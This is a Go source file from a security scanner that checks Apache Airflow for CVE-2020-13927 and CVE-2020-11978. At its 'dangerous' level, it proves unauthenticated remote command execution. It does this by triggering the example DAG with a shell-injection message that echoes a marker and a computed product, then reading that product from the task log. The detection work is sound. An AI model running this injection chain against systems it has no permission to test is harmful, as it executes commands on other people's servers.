package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"math/big"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Airflow{}) }

const (
	ruleAirflowAPI = "app.airflow.cve-2020-13927"
	ruleAirflowDAG = "app.airflow.cve-2020-11978"

	airflowDAG  = "example_trigger_target_dag"
	airflowTask = "bash_task"
	// airflowWait bounds the wait for the scheduler to run the triggered
	// task (dangerous level).
	airflowWait = 3 * time.Minute
)

// airflowPoll is how often the triggered task's state is read.
var airflowPoll = 5 * time.Second

var (
	// airflowPage recognizes Airflow's web UI.
	airflowPage = regexp.MustCompile(`<title>Airflow\b|/static/pin_100\.png|airflow\.apache\.org/docs/`)
	// airflowInjectable is the example DAG's command before the fix: the
	// run's conf["message"] written into the shell command itself (the fix
	// passes it in an environment variable).
	airflowInjectable = regexp.MustCompile(`dag_run\.conf\[\\?["']message\\?["']\]`)
)

// Airflow checks Apache Airflow before 1.10.11 for unauthenticated command
// execution, the two flaws Metasploit's apache_airflow_dag_rce chains:
//
//   - CVE-2020-13927: the experimental REST API's default authentication
//     backend lets anyone in, so anyone can trigger DAG runs (with their
//     own conf) and read what the API serves;
//   - CVE-2020-11978: the example DAG example_trigger_target_dag (loaded
//     by default) writes its run's conf["message"] into bash_task's shell
//     command, so a run triggered with a message of one's own runs it.
//
// Both are shown by reading: /api/experimental/test answering without
// credentials, and the task's command, served by the API, holding the
// message. At --level dangerous the check proves execution: it unpauses
// the DAG (paused again after, if it was), triggers a run whose message
// makes the shell print a random marker and a product of two numbers, waits
// for the scheduler to run it, and reads the product in the task's log
// (the web UI's log view, open without credentials where the API is). The
// run stays in the DAG's history. Validated on 1.10.10 and 1.10.11 in
// test/labs/airflow.
type Airflow struct{}

func (Airflow) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.airflow",
		Name: "Apache Airflow example DAG command execution (CVE-2020-11978, CVE-2020-13927)",
		Description: "On Apache Airflow, checks whether the experimental REST API answers without credentials, and " +
			"whether the example DAG example_trigger_target_dag puts a run's message into its shell command, by " +
			"reading both. Changes nothing.",
		Phase: engine.PhaseActive,
		// Both fixed in 1.10.11.
		Affects:       []engine.Affected{{Product: "apache_airflow", Versions: []string{"<1.10.11"}}},
		Intrusiveness: engine.Safe,
		Escalates: []engine.Escalation{{Level: engine.Dangerous, Adds: "Proves execution: unpauses the example DAG " +
			"(pausing it again after), triggers a run whose message makes the shell print a random marker and a " +
			"product, and reads it in the task's log. The run stays in the DAG's history."}},
		Tags:  []string{"apps", "airflow", "rce"},
		Rules: []string{ruleAirflowAPI, ruleAirflowDAG},
	}
}

// airflowBase is the base URL of the Airflow UI (its base_url: what
// comes before /admin/), or nil. It's a collected page that shows the UI,
// or the page a collected redirect to .../admin/ leads to (Airflow 1.x
// redirects its root there), fetched once.
func airflowBase(ctx context.Context, env *engine.Env) *url.URL {
	var redirect *url.URL
	for _, ex := range pages(env) {
		if loc := ex.Response.Header.Get("Location"); redirect == nil && ex.Response.StatusCode/100 == 3 && strings.HasSuffix(loc, "/admin/") {
			if u, err := ex.Request.URL.Parse(loc); err == nil && sameOrigin(u, env.Target) {
				redirect = u
			}
		}
		if isHTML(ex) && airflowPage.Match(ex.Body) {
			return airflowRoot(ex.Request.URL)
		}
	}
	if redirect == nil {
		return nil
	}
	ex, err := env.HTTP.Get(ctx, redirect.String())
	if err != nil || ex.Response.StatusCode != http.StatusOK || !airflowPage.Match(ex.Body) {
		return nil
	}
	return airflowRoot(redirect)
}

// airflowRoot is the base URL of the Airflow page at u.
func airflowRoot(page *url.URL) *url.URL {
	u := *page
	u.RawQuery, u.Fragment = "", ""
	if i := strings.Index(u.Path, "/admin/"); i >= 0 {
		u.Path = u.Path[:i+1]
	} else {
		u.Path = "/"
	}
	return &u
}

func (Airflow) Run(ctx context.Context, env *engine.Env) error {
	base := airflowBase(ctx, env)
	if base == nil {
		return nil
	}
	api := base.ResolveReference(&url.URL{Path: "api/experimental/"})
	test, err := env.HTTP.Get(ctx, api.ResolveReference(&url.URL{Path: "test"}).String())
	if err != nil || test.Response.StatusCode != http.StatusOK || !bytes.Contains(test.Body, []byte(`"status"`)) {
		return nil // the API refuses, or isn't there
	}
	emit(env, ruleAirflowAPI, test, finding.ConfidenceCertain, `"status"`, map[string]string{
		"api": api.String(),
	})

	dag := api.ResolveReference(&url.URL{Path: "dags/" + airflowDAG + "/"})
	task, err := env.HTTP.Get(ctx, dag.ResolveReference(&url.URL{Path: "tasks/" + airflowTask}).String())
	if err != nil || task.Response.StatusCode != http.StatusOK {
		return nil // the example DAGs aren't loaded
	}
	var t struct {
		BashCommand string `json:"bash_command"`
	}
	if json.Unmarshal(task.Body, &t) != nil || !airflowInjectable.MatchString(t.BashCommand) {
		return nil // fixed: the message goes in an environment variable
	}
	data := map[string]string{"dag": airflowDAG, "task": airflowTask, "bash_command": t.BashCommand}
	ex, conf := task, finding.ConfidenceFirm
	highlight := airflowInjectable.FindString(string(task.Body))
	if env.Allows(engine.Dangerous) {
		if proof, marker, how := proveAirflow(ctx, env, base, dag); proof != nil {
			ex, conf, highlight = proof, finding.ConfidenceCertain, marker
			data["proof"] = how
		} else if how != "" {
			env.Note("Airflow command execution not proved: " + how)
		}
	}
	emit(env, ruleAirflowDAG, ex, conf, highlight, data)
	return nil
}

// proveAirflow triggers a run of the example DAG whose message runs
// "echo <marker>-$((a*b))", and returns the task log showing the product,
// the text to highlight, and what was done; or nil and why not.
func proveAirflow(ctx context.Context, env *engine.Env, base, dag *url.URL) (*httpx.Exchange, string, string) {
	// Unpause the DAG (it has no schedule, so only the run triggered here
	// runs), and pause it again after if it was paused.
	paused := true
	if ex, err := env.HTTP.Get(ctx, dag.ResolveReference(&url.URL{Path: "paused"}).String()); err == nil && ex.Response.StatusCode == http.StatusOK {
		var p struct {
			IsPaused *bool `json:"is_paused"`
		}
		if json.Unmarshal(ex.Body, &p) == nil && p.IsPaused != nil {
			paused = *p.IsPaused
		}
	}
	if paused {
		if ex, err := env.HTTP.Get(ctx, dag.ResolveReference(&url.URL{Path: "paused/false"}).String()); err != nil || ex.Response.StatusCode != http.StatusOK {
			return nil, "", "the example DAG couldn't be unpaused"
		}
		defer func() {
			_, _ = env.HTTP.Get(context.WithoutCancel(ctx), dag.ResolveReference(&url.URL{Path: "paused/true"}).String())
		}()
	}

	b := make([]byte, 4)
	_, _ = rand.Read(b)
	marker := "yawast-" + hex.EncodeToString(b)
	x, y := airflowFactor(), airflowFactor()
	want := fmt.Sprintf("%s-%d", marker, x*y)
	body, _ := json.Marshal(map[string]any{"conf": map[string]string{
		"message": fmt.Sprintf(`"; echo %s-$((%d*%d)); #`, marker, x, y),
	}})
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, dag.ResolveReference(&url.URL{Path: "dag_runs"}).String(), bytes.NewReader(body))
	if err != nil {
		return nil, "", ""
	}
	req.Header.Set("Content-Type", "application/json")
	run, err := env.HTTP.Do(req)
	if err != nil || run.Response.StatusCode != http.StatusOK {
		return nil, "", "a run couldn't be triggered"
	}
	var r struct {
		ExecutionDate string `json:"execution_date"`
	}
	if json.Unmarshal(run.Body, &r) != nil || r.ExecutionDate == "" {
		return nil, "", "the triggered run's date wasn't given"
	}

	state := dag.ResolveReference(&url.URL{Path: "dag_runs/" + r.ExecutionDate + "/tasks/" + airflowTask})
	state.RawPath = dag.Path + "dag_runs/" + url.PathEscape(r.ExecutionDate) + "/tasks/" + airflowTask
	deadline := time.Now().Add(airflowWait)
	done := false
	for !done && time.Now().Before(deadline) {
		select {
		case <-ctx.Done():
			return nil, "", ""
		case <-time.After(airflowPoll):
		}
		ex, err := env.HTTP.Get(ctx, state.String())
		if err != nil || ex.Response.StatusCode != http.StatusOK {
			continue
		}
		var s struct {
			State string `json:"state"`
		}
		if json.Unmarshal(ex.Body, &s) == nil && (s.State == "success" || s.State == "failed") {
			done = true
		}
	}
	if !done {
		return nil, "", "the triggered run didn't finish within " + airflowWait.String() + " (is the scheduler running?)"
	}
	logURL := base.ResolveReference(&url.URL{Path: "admin/airflow/get_logs_with_metadata", RawQuery: url.Values{
		"dag_id": {airflowDAG}, "task_id": {airflowTask}, "execution_date": {r.ExecutionDate},
		"try_number": {"1"}, "metadata": {"null"},
	}.Encode()})
	log, err := env.HTTP.Get(ctx, logURL.String())
	if err != nil || !bytes.Contains(log.Body, []byte(want)) {
		return nil, "", "the run finished, but its log (" + logURL.Path + ") didn't show the marker"
	}
	return log, want, fmt.Sprintf("a run triggered with message %q printed %s in the task's log", fmt.Sprintf(`"; echo %s-$((%d*%d)); #`, marker, x, y), want)
}

// airflowFactor is a random number from 100 to 999, for a product a
// proof asks the target to compute.
func airflowFactor() int64 {
	n, _ := rand.Int(rand.Reader, big.NewInt(900))
	return n.Int64() + 100
}
